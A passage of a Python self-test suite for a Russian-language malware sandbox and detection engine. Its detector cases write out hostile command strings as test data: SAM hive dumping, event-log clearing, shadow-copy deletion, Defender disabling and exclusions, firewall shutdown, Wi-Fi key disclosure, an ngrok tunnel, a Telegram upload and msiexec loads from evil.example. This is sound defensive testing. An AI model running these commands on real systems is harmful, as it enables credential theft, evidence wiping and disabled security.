"""Проверка «Полигона»: оценка поступков, недоверие к отчёту, клетка процесса, поддельный ПК. Вирусов здесь нет.

Запуск:  python -X utf8 dev\\polygon_selftest.py            — без эмулятора, секунды
         python -X utf8 dev\\polygon_selftest.py --sims ПАПКА — ещё и имитаторы (dev\\polygon\\sims.c), нужен скачанный эмулятор
"""
import base64
import json
import os
import shutil
import socket
import struct
import subprocess
import sys
import tempfile

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT_DIR)
if "--sims" in sys.argv:
    os.environ["POLYGON_PC"] = "User,DESKTOP-K7Q2M1A"          # имитаторы работают только на ПК с этим именем
import polygon as P  # noqa: E402
import polygon_box as box  # noqa: E402
import polygon_judge as J  # noqa: E402
import polygon_pc as pc  # noqa: E402

OK, FAIL = [], []
SIMS = {"ransom": "threat", "stealer": "threat", "sleeper": "threat", "loader": "suspicious", "inject": "threat", "hollow": "threat", "patch": "suspicious", "clipper": "threat",
        "unpack": "clean", "defender": "threat", "keylog": "suspicious", "typed": "threat", "poll": "threat", "badout": "threat", "shell": "threat", "plain": "clean", "setup": "clean"}


def check(name, cond, detail=""):
    (OK if cond else FAIL).append(name)
    if not cond:
        print("НЕТ:", name, detail)


def level(*events, disk=None, trusted=False, name="app.exe", repeats=None):
    c = J.Case()
    if trusted:
        c.add("SIG_TRUSTED")
    dec = {"c:\\d\\a.docx": ("user", b"1"), "c:\\d\\b.jpg": ("user", b"1"), "c:\\d\\c.pdf": ("user", b"1"), "c:\\u\\login data": ("secret:browser", b"1"),
           "c:\\u\\local state": ("secret:aux", b"1"), "c:\\u\\wallet.dat": ("secret:wallet", b"1")}
    J.assess(c, {"events": [[0, *e] for e in events], "repeats": repeats or {}}, dec, disk or {}, [], "sha", name, trusted)
    return c.verdict()[0], set(c.acts)


def gemini_tests():
    """Замечания Gemini от 26.12: каждое — отдельной проверкой."""
    def cmd(c, f=J.judge_command):
        k = J.Case()
        f(k, c)
        return set(k.acts)
    sys32 = "\"C:\\Windows\\System32\\"
    for name, c, code in (
            ("кавычки вокруг reg.exe", sys32 + "reg.exe\" save HKLM\\SAM C:\\Temp\\s", "CRED_DUMP"), ("кавычки вокруг wevtutil", sys32 + "wevtutil.exe\" cl Security", "LOG_WIPE"),
            ("net.exe stop", "net.exe stop eventlog", "LOG_WIPE"), ("обратный апостроф", "powershell -c Clear-Event`Log Security", "LOG_WIPE"), ("слово по кусочкам", "('Clear-Ev'+'entLog') Security", "LOG_WIPE"),
            ("& внутри значения", "reg add \"HKCU\\Software\\Microsoft\\Command Processor\" /v AutoRun /d \"calc & C:\\Temp\\e.exe\" /f", "LOGON"),
            ("двойные черты в JScript", 'sh.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\U", "C:\\\\Users\\\\a\\\\AppData\\\\e.exe")', "AUTORUN_ODD"),
            ("HKU: с двоеточием", "Set-ItemProperty -Path \"HKU:\\S-1-5-21-1\\Environment\" -Name UserInitMprLogonScript -Value \"C:\\x.bat\"", "LOGON"),
            ("параметры schtasks в любом порядке", "schtasks /tn \"U\" /tr \"C:\\Users\\a\\AppData\\x.exe\" /create", "AUTORUN_ODD")):
        check("правила: " + name, code in cmd(c), cmd(c))
    check("правила: обычная запись программы — не улика", not cmd("reg add HKCU\\Software\\App /v Path /d \"C:\\Program Files\\App\\a.exe\" /f"))
    check("тысячи комментариев не прячут команду", "LOG_WIPE" in cmd("# просто слова\n" * 9000 + "Clear-EventLog Security\n", J.judge_text))
    check("[char] с нулём впереди", J.text_layers(b"[char]065+[char]0x42")[0].strip("'") == "AB")
    mine, his = "bc1q" + "q" * 38, "bc1q" + "a" * 38
    check("подмена кошелька видна, даже если вор потом перечитал буфер", "CLIP_SWAP" in level(("clip_get", mine), ("clip_set", his), ("clip_get", his))[1])
    check("вернула тот же адрес — не подмена", "CLIP_SWAP" not in level(("clip_get", mine), ("clip_set", mine))[1])
    check("чужое имя не прячет внедрение", level(("remote_write", "explorer.exe"), ("remote_thread", "explorer.exe"), name="explorer.exe")[0] == "threat")
    d = tempfile.mkdtemp()
    try:                                                   # тысячи пустых файлов не прячут порчу документа и новую программу
        base = os.path.join(d, "filesys", "c")
        for i in range(3100):
            p = os.path.join(base, "0", str(i // 500), str(i))
            os.makedirs(os.path.dirname(p), exist_ok=True)
            open(p, "wb").close()
        os.makedirs(os.path.join(base, "users"))
        for n, x in (("a.docx", b"other"), ("s.exe", b"MZ" + b"x" * 100)):
            with open(os.path.join(base, "users", n), "wb") as f:
                f.write(x)
        r = P.changes(d, {"c:\\users\\a.docx": ("user", b"first"), "c:\\users\\b.docx": ("user", b"1")}, os.path.join(base, "none"))
        check("диск: порча и новая программа видны среди тысяч файлов", r.get("c:\\users\\a.docx", "?")[0] == "changed" and r.get("c:\\users\\b.docx", "?")[0] == "gone"
              and bool(r.get("c:\\users\\s.exe", (0,) * 4)[3]), {k: v[0] for k, v in r.items() if "users" in k})
    finally:
        shutil.rmtree(d, ignore_errors=True)


def judge_tests():
    run = "\\REGISTRY\\USER\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    bad = {p: ("changed", b"", "", None) for p in ("c:\\d\\a.docx", "c:\\d\\b.jpg", "c:\\d\\c.pdf")}
    cases = [
        ("порча трёх документов — опасно", level(disk=bad), "threat"),
        ("подпись не спасает от порчи документов", level(disk=bad, trusted=True), "threat"),
        ("один изменённый документ — ещё не вирус", level(disk={"c:\\d\\a.docx": bad["c:\\d\\a.docx"]}), "clean"),
        ("пароли браузера и кошелёк — опасно", level(("read", "C:\\u\\Login Data"), ("read", "C:\\u\\wallet.dat")), "threat"),
        ("только пароли браузера — подозрительно", level(("read", "C:\\u\\Login Data")), "suspicious"),
        ("настройки браузера — не пароли", level(("read", "C:\\u\\Local State")), "clean"),
        ("обычная автозагрузка — не улика", level(("reg_set", run, "App", "\"C:\\Program Files\\App\\a.exe\" /tray")), "clean"),
        ("автозагрузка из AppData — подозрительно", level(("reg_set", run, "App", "C:\\Users\\User\\AppData\\Roaming\\x.exe")), "suspicious"),
        ("браузер пишет в свою копию — норма", level(("remote_write", "app.exe"), ("remote_thread", "app.exe")), "clean"),
        ("внедрение в проводник — опасно", level(("remote_write", "explorer.exe"), ("remote_thread", "explorer.exe")), "threat"),
        ("удаление теневых копий — опасно", level(("run", "", "vssadmin.exe Delete Shadows /all")), "threat"),
        ("список теневых копий — норма", level(("run", "", "vssadmin.exe list shadows")), "clean"),
        ("отключение Защитника через шифрованную команду", level(("run", "", "powershell -enc " + base64.b64encode(
            "Set-MpPreference -DisableRealtimeMonitoring $true".encode("utf-16le")).decode())), "threat"),
        ("сон и проверка на слежку сами по себе — не вирус", level(("sleep", 9000), ("reg_probe", "x", "VBox")), "clean"),
        ("горячие клавиши без отправки — не вирус", level(("hook", 13, 0)), "clean"),
        ("опрос клавиш и отправка — подозрительно", level(("net_send", 4), repeats={"keys": 500}), "suspicious"),
        ("пустой журнал — ничего плохого", level(), "clean"),
        ("обрезанные записи не ломают разбор", level(("reg_set",), ("run",), ("read",), ("remote_write",), ("sleep",), ("hook",), ("service_new",) + ("x",)), "clean"),
    ]
    for name, (got, acts), want in cases:
        check(name, got == want, f"{got} {acts}")
    c = J.Case()
    c.add("UNSIGNED")
    L = []
    check("не заработал — «не удалось проверить», а не «чисто»", J.conclude(c, ["none"], L.append, 1)[1][0] == "unknown")
    say, cv = [], J.Coverage()
    cv.append("full")
    cv.miss("static", "код самой программы прочитан, но не выполнялся")
    J.conclude(J.Case(), cv, say.append, 1)
    check("итог говорит, чего именно не досмотрел", any("Чего не досмотрел" in x and "не выполнялся" in x for x in say), say)
    say = []
    J.conclude(J.Case(), J.Coverage(["full"]), say.append, 1)
    check("досмотрел всё — лишнего не пишет", not any("досмотрел" in x for x in say), say)
    check("слова «безопасен» в хорошем итоге нет", "Плохого не увидел" == J.conclude(c, ["full"], L.append, 1)[1][1])


def make_ole(streams):
    """Маленький файл OLE: каждый поток не короче 4096 байт, чтобы обойтись без мини-потоков."""
    S, secs, ents = 512, [], []
    for n, b in streams.items():
        b = b.ljust(4096, b"\0")
        ents.append((n, 2, len(secs), len(b)))
        k = (len(b) + S - 1) // S
        for i in range(k):
            secs.append((b[i * S:(i + 1) * S].ljust(S, b"\0"), len(secs) + 1 if i < k - 1 else 0xFFFFFFFE))
    d = b""
    for n, t, start, size in [("Root Entry", 5, 0xFFFFFFFE, 0)] + ents:
        u = n.encode("utf-16le") + b"\0\0"
        d += u.ljust(64, b"\0") + struct.pack("<HBB", len(u), t, 1) + b"\xff" * 12 + b"\0" * 36 + struct.pack("<IQ", start, size)
    first = len(secs)
    d = d.ljust((len(d) + S - 1) // S * S, b"\0")
    for i in range(0, len(d), S):
        secs.append((d[i:i + S], len(secs) + 1 if i + S < len(d) else 0xFFFFFFFE))
    fat = [x[1] for x in secs] + [0xFFFFFFFD]
    head = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + struct.pack("<HHHHH", 62, 3, 0xFFFE, 9, 6) + b"\0" * 6
    head += struct.pack("<IIIIIIIII", 0, 1, first, 0, 4096, 0xFFFFFFFE, 0, 0xFFFFFFFE, 0) + struct.pack("<I", len(secs)) + b"\xff" * 432
    return head + b"".join(x[0] for x in secs) + struct.pack("<128I", *fat, *[0xFFFFFFFF] * (128 - len(fat)))


def squeeze(t):
    """Макрос в том виде, в каком он лежит в документе: кусок без повторов, только признаки «дальше обычные буквы»."""
    b = b"".join(b"\0" + t[i:i + 8] for i in range(0, len(t), 8))
    return b"\1" + struct.pack("<H", 0xB000 | len(b) - 1) + b


def inside_tests():
    tar = os.path.join(os.environ["SystemRoot"], "System32", "tar.exe")
    with tempfile.TemporaryDirectory() as d:
        src = os.path.join(d, "src")
        os.makedirs(src)
        with open(os.path.join(src, "hello.bat"), "w") as f:
            f.write("@echo off\necho hi\n")
        with open(os.path.join(src, "readme.txt"), "w") as f:
            f.write("просто текст")
        for ext, form, more in (("zip", "zip", []), ("7z", "7zip", []), ("iso", "iso9660", []), ("tar", "ustar", []),
                                ("zip", "zip", ["--options", "zip:encryption=aes256", "--passphrase", "infected"])):
            p = os.path.join(d, ("p." if more else "a.") + ext)
            r = subprocess.run([tar, "-cf", p, "--format", form, *more, "-C", src, "."], capture_output=True)
            if r.returncode:
                print("  пропуск: этот Windows не умеет создавать", form)
                continue
            got = [os.path.basename(x) for x in P.unpack(p, os.path.basename(p), d)[1]]
            check(f"вскрывается {ext}{' с паролем' if more else ''}", got == ["hello.bat"], got)
        txt = b'Attribute VB_Name = "M"\r\nSub AutoOpen()\r\nx = Shell("calc.exe", 0)\r\nEnd Sub\r\n'
        quiet = b'Attribute VB_Name = "M"\r\nSub Total()\r\nRange("A1").Value = 5\r\nEnd Sub\r\n'
        for name, body, want in (("макрос, который сам запускает программу", txt, "suspicious"), ("обычный макрос с расчётом", quiet, "clean")):
            p = os.path.join(d, "doc.doc")
            with open(p, "wb") as f:
                f.write(make_ole({"VBA": b"", "Module1": b"\7" * 40 + squeeze(body)}))
            L = []
            v = P._analyze(p, L.append, lambda: False, False, lambda s: None)[1][0]
            check(name, v == want, f"{v} {L}")
        for name, cmd, depth, notes, want in (
                ("ярлык под видом документа", "C:\\Windows\\System32\\cmd.exe /c echo hi", 0, ["minimized"], "suspicious"),
                ("ярлык в архиве запускает скрипт", "C:\\Windows\\System32\\wscript.exe a.js", 1, [], "suspicious"),
                ("обычный ярлык программы", "C:\\Program Files\\App\\app.exe", 0, [], "clean"),
                ("ярлык командной строки разработчика", "C:\\Windows\\System32\\cmd.exe /k vcvars64.bat", 1, [], "clean")):
            c = J.Case()
            J.contents(c, "a.lnk", [("link", cmd)], notes, depth, lambda s: None)
            check(name, c.verdict()[0] == want, c.acts)
        with open(os.path.join(d, "bad.7z"), "wb") as f:
            f.write(b"7z\xbc\xaf\x27\x1c" + os.urandom(5000))
        check("битый архив не ломает проверку", P._analyze(os.path.join(d, "bad.7z"), lambda s: None, lambda: False, False, lambda s: None)[1][0] == "unknown")


def script_tests():
    d = tempfile.mkdtemp(prefix="pg_")
    try:
        inner = base64.b64encode("Add-MpPreference -ExclusionPath C:\\".encode("utf-16le")).decode()
        for name, text, want in (
                ("a.ps1", f"powershell -enc {inner}", "threat"), ("b.ps1", "$a='Add-MpPre'+'ference -Exclusion'+'Path C:\\'; iex $a", "threat"),
                ("c.bat", "@echo off\r\ncopy a.txt b.txt\r\npause", "clean"), ("d.ps1", "Get-ChildItem C:\\ | Sort-Object Length", "clean")):
            p = os.path.join(d, name)
            with open(p, "w", encoding="utf-8") as f:
                f.write(text)
            c = J.Case()
            J.passport(c, p, name, lambda s: None)
            check("скрипт " + name, c.verdict()[0] == want, str(c.acts))
        c = J.Case()
        J.passport(c, p, "Договор.pdf.ps1", lambda s: None)
        check("двойное расширение замечено", "FAKE_NAME" in c.acts)
    finally:
        shutil.rmtree(d, ignore_errors=True)


def report_tests():
    d = tempfile.mkdtemp(prefix="pg_")
    try:
        p = os.path.join(d, "report.json")
        for name, body in (("мусор", "{{{"), ("список", "[]"), ("число", "5"), ("глубокая вложенность", "[" * 200000)):
            with open(p, "w") as f:
                f.write(body)
            check("битый отчёт не принят: " + name, P.read_report(p) is None)
        with open(p, "w") as f:
            json.dump({"events": [[0, "run", "", "x" * 99999], "bad", [1], [0, 5]], "dumps": [{"file": "..\\..\\secret"}, 7], "repeats": 3, "sec": "a"}, f)
        r = P.read_report(p)
        check("длинные строки обрезаны, кривые записи выброшены", r and len(r["events"]) == 1 and len(r["events"][0][3]) == 1500, str(r)[:200])
        check("снимок памяти вне папки не читается", P.dumps(d, r) == [])
        check("путь наружу из поддельного ПК запрещён", pc.host_path(d, "c:\\..\\..\\windows\\x") is None and pc.host_path(d, "d:\\x") is None)
    finally:
        shutil.rmtree(d, ignore_errors=True)


BOX = r"""
import os, socket, subprocess, sys
r = []
def t(name, f):
    try: f(); r.append(name)
    except BaseException: pass
t("profile", lambda: open(os.path.join(sys.argv[2], "polygon_escape.txt"), "w").write("x"))
t("child", lambda: subprocess.run(["cmd.exe", "/c", "exit"], check=True))
t("mem", lambda: bytearray(4 << 30))
t("env", lambda: os.environ["USERNAME"])
t("docs", lambda: open(os.path.join(sys.argv[2], "secret.txt")).read())
import socket
t("net", lambda: socket.create_connection(("127.0.0.1", int(sys.argv[3])), 3))
t("own", lambda: open(os.path.join(sys.argv[1], "own.txt"), "w").write("x"))
open(os.path.join(sys.argv[1], "res.txt"), "w").write(" ".join(r))
"""


def box_tests():
    d, home = tempfile.mkdtemp(prefix="pg_"), tempfile.mkdtemp(prefix="pg_home_")
    try:
        s = os.path.join(d, "t.py")
        with open(s, "w") as f:
            f.write(BOX)
        box.low_dir(d)
        with open(os.path.join(home, "secret.txt"), "w") as f:
            f.write("личное")
        srv = socket.create_server(("127.0.0.1", 0))
        code = box.run([sys.executable, "-I", s, d, home, str(srv.getsockname()[1])], d, box.clean_env(d), 30)
        srv.close()
        full = full_cage()
        check("клетка: полная, если Python лежит внутри ScanHub", box.last["container"] or not full)
        p = os.path.join(d, "res.txt")
        got = open(p).read().split() if os.path.exists(p) else None
        check("клетка: пишет только в свою папку, без чужих программ, памяти и личных данных", code == 0 and got == (["own"] if full else ["docs", "net", "own"]), f"{code} {got}")
        with open(s, "w") as f:
            f.write("while True: pass")
        check("клетка: зависший процесс убит по времени", box.run([sys.executable, "-I", s], d, box.clean_env(d), 2) is None)
    finally:
        shutil.rmtree(d, ignore_errors=True)
        shutil.rmtree(home, ignore_errors=True)


def pc_tests():
    d = tempfile.mkdtemp(prefix="pg_")
    try:
        a, b = pc.files(os.path.join(d, "1")), pc.files(os.path.join(d, "2"))
        check("приманки каждый раз новые", {k for k in a if a[k][0] == "user"} != {k for k in b if b[k][0] == "user"})
        check("нетронутый диск — изменений нет", P.changes(os.path.join(d, "1"), a, "") == {})
        t = pc.template(os.path.join(d, "t"))
        raw = b"".join(open(os.path.join(t, f), "rb").read() for f in ("SOFTWARE", "SYSTEM", "NTUSER.DAT"))
        check("на поддельном ПК свои имена", pc.USER not in ("User", "") and pc.PCNAME.startswith("DESKTOP-") or "POLYGON_PC" in os.environ)
        for what in {os.environ.get("USERNAME", ""), os.environ.get("COMPUTERNAME", "")} - {"", "User", "runneradmin"}:
            check("в реестре поддельного ПК нет имени владельца и настоящего ПК", what.encode("utf-16le").lower() not in raw.lower(), "нашлось")
    finally:
        shutil.rmtree(d, ignore_errors=True)


def speed_tests():
    """Текст, на котором разбор мог бы застрять: вирус подсунул бы такой нарочно."""
    import time
    for name, t in (("скобки без кавычек", "{1}" * 400000), ("кавычка и скобки", "'" + "{1}a" * 300000), ("числа", "255," * 400000 + "x"), ("пробелы", "'a' " + " " * 900000 + "x"),
                    ("одна длинная строка", "a.replace('b" * 90000), ("base64", "QUJD" * 300000 + "!"), ("кавычки", "'" * 900000), ("команды", "schtasks wmic bcdedit " * 40000)):
        t0 = time.time()
        for x in J.text_layers(t.encode()):
            J.hunter.script_signals(x)
            for line in x.splitlines()[:4000]:
                J.judge_command(J.Case(), line[:4000])
        check(f"разбор не зависает: {name}", time.time() - t0 < 8, f"{time.time() - t0:.1f} с")


def small_tests():
    """Мелочи, на которых движок уже спотыкался. Нужен скачанный эмулятор."""
    with tempfile.TemporaryDirectory() as d:
        p = os.path.join(d, "tiny.bat")
        with open(p, "w") as f:
            f.write("@echo hi\n")
        r = P.run(p, "tiny.bat", "script", 40)[0]
        check("скрипт в несколько байт запускается", r["stop"] == "exit" and not r["error"], r.get("error"))
        P._cage["full"] = False                            # на каких-то ПК полная клетка не заработает: запасная обязана
        r = P.run(p, "tiny.bat", "script", 40)[0]
        P._cage["full"] = True
        check("запасная клетка работает", r["stop"] == "exit" and not r["error"] and not box.last["container"], r.get("error"))
    for folder in ("System32", "SysWOW64"):
        p = os.path.join(os.environ["SystemRoot"], folder, "version.dll")
        r = P.run(p, "version.dll", "dll", 40, neighbours=False)[0]
        check(f"библиотека из {folder} загружается", P.coverage(r, "dll") != "none", f"{r['stop']} {r.get('exit')} {r.get('error')}")
        check("эмулятор работает в полной клетке", box.last["container"] or not full_cage())


def full_cage():
    return "POLYGON_LET" in os.environ or os.path.normcase(sys.executable).startswith(os.path.normcase(ROOT_DIR) + os.sep)


def review_tests():
    """Случаи из рецензии: на каждом движок раньше ошибался."""
    import time
    import zipfile
    import polygon_open as O

    def text(t):
        c = J.Case()
        J.judge_text(c, t)
        return set(c.acts)
    t0 = time.time()
    bomb = '$x = "aaaaaaaa"\n$x ' + " ".join(f"-replace '{a}','{b * 20}'" for a, b in zip("abcdefghij", "bcdefghijk"))
    J.text_layers(bomb.encode())
    check("цепочка замен не съедает память", time.time() - t0 < 5)
    check("папка сборки в исключениях — подозрительно, но не «опасно»", "AV_OFF" not in text("Add-MpPreference -ExclusionPath D:\\build\\out") and "AV_EXCL" in text("Add-MpPreference -ExclusionPath D:\\build\\out"))
    check("исключение для всего диска — «опасно»", "AV_OFF" in text("Add-MpPreference -ExclusionPath 'C:\\'"))
    check("чужой процесс с похожим именем — не антивирус", "AV_KILL" not in text("taskkill /f /im navplayer.exe"))
    check("4000 пустых строк не прячут команду", "FW_OFF" in text("\n" * 9000 + "netsh advfirewall set allprofiles state off"))
    check("установка в свою папку программ — обычная автозагрузка", not J.ODD_RE.search("C:\\Users\\User\\AppData\\Local\\Programs\\App\\app.exe"))
    c = J.Case()
    c.add("SIG_TRUSTED")
    c.add("LOGON")
    check("подпись не оправдывает подмену входа в Windows", c.verdict()[0] == "suspicious")
    c = J.Case()
    J.contents(c, "a.docx", [("template", "http://evil.example?x=.microsoft.com/t.dotm")], [], 0, lambda s: None)
    check("чужой адрес под видом Microsoft", "TEMPLATE" in c.acts)
    rep = {"events": [[0, "remote_write", "svchost.exe"], [0, "remote_thread", "svchost.exe"]], "repeats": {}}
    c = J.Case()
    J.assess(c, rep, {}, {}, [], "", "svchost.exe", False)
    check("вирус с именем системной программы пойман на внедрении", "INJECT" in c.acts)
    c = J.Case()
    J.assess(c, {"events": [[0, "remote_write", "chrome_1.exe"], [0, "remote_thread", "chrome_1.exe"]], "repeats": {}}, {}, {}, [], "", "chrome#1.exe", False)
    check("своя копия программы — не чужая", not c.acts)
    pics = {f"c:\\users\\u\\downloads\\app\\{x}\\readme.txt": ("new", b"", "1", None) for x in ("en", "ru")}
    c = J.Case()
    J.assess(c, {"events": [], "repeats": {}}, {}, pics, [], "", "a.exe", False)
    check("описания на двух языках — не записка вымогателя", "NOTE" not in c.acts)
    mine, other = "0x" + "a1" * 20, "0x" + "b2" * 20
    for what, get, put, want in (("подмена адреса кошелька", mine, other, True), ("тот же адрес", mine, mine, False), ("обычный текст", mine, "привет", False),
                                 ("другая монета", mine, "T" + "a" * 33, False)):
        c = J.Case()
        J.assess(c, {"events": [[0, "clip_get", get], [0, "clip_set", put]], "repeats": {}}, {}, {}, [], "", "a.exe", False)
        check(f"буфер обмена: {what}", ("CLIP_SWAP" in c.acts) == want, dict(c.acts))
    c = J.Case()
    J.assess(c, {"events": [[0, "clip_set", other]], "repeats": {}}, {}, {}, [], "", "a.exe", False)
    check("буфер обмена: кошелёк копирует свой адрес", "CLIP_SWAP" not in c.acts)
    # вторая рецензия правок
    for what, t in (("пустые строки", "\n" * 900000), ("пробелы после значения", "$a='x'" + " " * 900000 + "!"), ("пробелы в set", "set a=" + " " * 900000 + "|")):
        t0 = time.time()
        text(t)
        check(f"разбор не зависает: {what}", time.time() - t0 < 5, f"{time.time() - t0:.1f} с")
    t0 = time.time()
    J.rules.registry_code("HKLM\\SOFTWARE\\Microsoft\\NetSh", "x", "\\a" * 300000)
    check("разбор не зависает: длинное значение реестра", time.time() - t0 < 2)
    fw = "netsh advfirewall set allprofiles state off"
    check("команда в кавычках — не примечание", "FW_OFF" in text("'" + fw + "' | iex"))
    c = J.Case()
    J.judge_text(c, "' " + fw, True)
    check("примечание в VBScript — не команда", not c.acts)
    check("слово, разорванное переносом, склеено", "FW_OFF" in text(fw.replace("firewall", "fire^\nwall")))
    check("значение переменной подставлено", "FW_OFF" in text("set x=advfirewall\nnetsh %x% set allprofiles state off"))
    c = J.Case()
    J.assess(c, {"events": [], "repeats": {}}, {}, {f"c:\\users\\u\\{a}\\icon.png": ("new", b"", a, None) for a in ("documents", "desktop")}, [], "", "a.exe", False)
    check("разные картинки с одним именем — не записка", "NOTE" not in c.acts)
    code = J.rules.registry_code
    nt = "HKEY_CURRENT_USER\\Software\\Microsoft\\"
    check("обычные записи в реестр не тревожат", not (code(nt[:27] + "MyApp\\Windows", "run", "1") or code("HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\NetSh", "4", "C:\\Windows\\System32\\ifmon.dll")
                                                     or code(nt + "Office\\16.0\\Word\\Security", "VBAWarnings", "2")))
    check("опасные записи в реестр видны", code(nt + "Windows NT\\CurrentVersion\\Windows", "load", "x.exe") == "LOGON" and code("HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\NetSh", "4", "C:\\Temp\\a.dll") == "LOGON"
          and code(nt + "Office\\16.0\\Word\\Security", "VBAWarnings", "1") == "LOCKS")
    c = J.Case()
    J.judge_registry(c, "HKEY_CURRENT_USER\\Software\\Classes\\CLSID\\{00000000-0000-0000-0000-000000000001}\\TreatAs", "", "{00000000-0000-0000-0000-000000000002}")
    check("подмена компонента через TreatAs", "COM_HIJACK" in c.acts)
    check("поддельный адрес Microsoft для msiexec", "LOL_LOAD" in text("msiexec /q /i https://microsoft.com.evil.example/a.msi") and "LOL_LOAD" not in text("msiexec /q /i https://aka.download.microsoft.com/a.msi"))
    c = J.Case()
    cmd = ("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v X /d C:\\Users\\Public\\" + "a" * 90)[:80].encode()
    J.python_code(c, b"\0\xfa" + bytes([len(cmd)]) + cmd + b"\0", "a.exe", True, False)
    check("команда внутри программы на Python прочитана целиком", {"AUTORUN", "AUTORUN_ODD"} & set(c.acts), len(cmd))

    class Links:
        def __init__(self):
            self.commands, self.notes = [], []

        def note(self, n):
            self.notes.append(n)

    def lnk(items, base=None, tail=b"", cut=None):
        ids = b"".join(struct.pack("<H", len(x) + 2) + x for x in items) + b"\0\0"
        b = struct.pack("<I", 0x4C) + b"\0" * 16 + struct.pack("<I", 1 | (2 if base is not None else 0) | 32) + b"\0" * 36 + struct.pack("<I", 1) + b"\0" * 12
        b += struct.pack("<H", len(ids)) + ids
        if base is not None:
            t = base + b"\0" + tail + b"\0"
            b += struct.pack("<7I", 28 + len(t), 28, 1, 0, 28, 0, 28 + len(base) + 1) + t
        out = Links()
        O.link((b + struct.pack("<H", 4) + b"/abc")[:cut], out)
        return [x for _, x in out.commands]
    import struct
    disk, folder, exe = b"\x2fC:\\\0", b"\x31" + b"\0" * 11 + b"Tools\0", b"\x32" + b"\0" * 11 + b"one.exe\0"
    check("ярлык с двумя разными целями: видны обе", lnk([disk, folder, exe], b"C:\\Windows\\two.exe") == ["C:\\Tools\\one.exe /abc", "C:\\Windows\\two.exe /abc"], lnk([disk, folder, exe], b"C:\\Windows\\two.exe"))
    check("ярлык: папка и имя склеены правильно", lnk([], b"C:\\Windows", b"two.exe") == ["C:\\Windows\\two.exe /abc"], lnk([], b"C:\\Windows", b"two.exe"))
    check("ярлык: имя по два байта на букву", lnk([disk, b"\x36" + b"\0" * 11 + "one.exe".encode("utf-16le") + b"\0\0"]) == ["C:\\one.exe /abc"])
    for n in range(80, 150, 3):
        lnk([disk, folder, exe], b"C:\\Windows\\two.exe", cut=n)
    check("обрезанный ярлык не роняет разбор", True)
    with tempfile.TemporaryDirectory() as d:
        p = os.path.join(d, "a.zip")
        with zipfile.ZipFile(p, "w") as z:
            for n, b in (("AUX.bat", "echo 1"), ("2_x.bat", "echo 2"), ("a/x.bat", "echo 3"), ("b/x.bat", "echo 4"), ("last.bat", "echo 5")):
                z.writestr(n, b)
        files = P.unpack(p, "a.zip", d)[1]
        got = set()
        for f in files:
            with open(f, "rb") as h:
                got.add(h.read())
        check("странные и одинаковые имена в архиве ничего не прячут", len(got) == 5, [os.path.basename(f) for f in files])
        rel = os.path.join(d, "t.docx")
        with zipfile.ZipFile(rel, "w") as z:
            z.writestr("word/_rels/settings.xml.rels", '<Relationships><Relationship Target="http://evil.example/t.dotm" Id="1" Type="http://x/attachedTemplate"/></Relationships>')
        check("ссылка на шаблон при любом порядке записи", P.unpack(rel, "t.docx", d)[2] == [("template", "http://evil.example/t.dotm")])
        base = os.path.join(d, "root", "filesys")
        os.makedirs(base)
        if subprocess.run(["cmd", "/c", "mklink", "/J", os.path.join(base, "c"), os.path.join(os.environ["SystemRoot"], "Media")], capture_output=True).returncode == 0:
            try:
                P.changes(os.path.join(d, "root"), {}, "")
                bad = True
            except OSError:
                bad = False
            os.rmdir(os.path.join(base, "c"))
            check("подменённая папка прогона не читается", not bad)
    b = bytearray(1536)
    b[:8], b[30:34] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", struct.pack("<HH", 9, 6)
    struct.pack_into("<I", b, 68, 0)
    t0 = time.time()
    try:
        O.ole(bytes(b))
    except Exception:
        pass
    check("зацикленный документ не съедает память", time.time() - t0 < 3)


def fresh_tests():
    """Приёмы, добавленные 26.12: у каждого есть опасный пример и похожий обычный."""
    def cmd(c, f=J.judge_command):
        k = J.Case()
        f(k, c)
        return set(k.acts)
    for code, bad, good in (
            ("ROOT_CERT", "certutil -addstore -f Root C:\\Temp\\ca.cer", "certutil -hashfile a.iso SHA256"),
            ("PROXY", "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\" /v AutoConfigURL /d http://a.example/p.pac /f",
             "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\" /v ProxyServer /d 127.0.0.1:8888 /f"),
            ("BROWSER_SPY", "chrome.exe --remote-debugging-port=9222 --user-data-dir=\"C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\"", "chrome.exe --remote-debugging-port=9222 --user-data-dir=C:\\dev\\profile"),
            ("SAFE_MODE", "bcdedit /set {current} safeboot minimal", "bcdedit /enum"),
            ("TUNNEL", "ngrok tcp 3389", "ngrok version"),
            ("UPLOAD", "curl -F document=@C:\\a.zip https://api.telegram.org/bot1/sendDocument", "curl -F file=@a.zip https://intranet.example/upload"),
            ("TRACES", "del %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt", "del C:\\build\\history.txt"),
            ("WIFI", "netsh wlan show profile name=home key=clear", "netsh wlan show profiles"),
            ("LOL_RUN", "regasm.exe /U C:\\Users\\a\\AppData\\Local\\Temp\\x.dll", "regasm.exe C:\\Program Files\\App\\x.dll"),
            ("HIDE_USER", "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList\" /v help /t REG_DWORD /d 0 /f", "net user"),
            ("LOCKS", "reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System /v EnableSmartScreen /t REG_DWORD /d 0 /f", "reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System /v EnableSmartScreen /t REG_DWORD /d 1 /f")):
        check("приём " + code, code in cmd(bad), cmd(bad))
        check("обычная команда вместо " + code, code not in cmd(good), cmd(good))
    # порядок слов, большие и маленькие буквы, похожие имена
    for code, cs in {"TUNNEL": ("ssh -R 8080:127.0.0.1:80 u@h.example", "msiexec /qn /i ScreenConnect.msi", "msiexec /i ScreenConnect.msi /qn"),
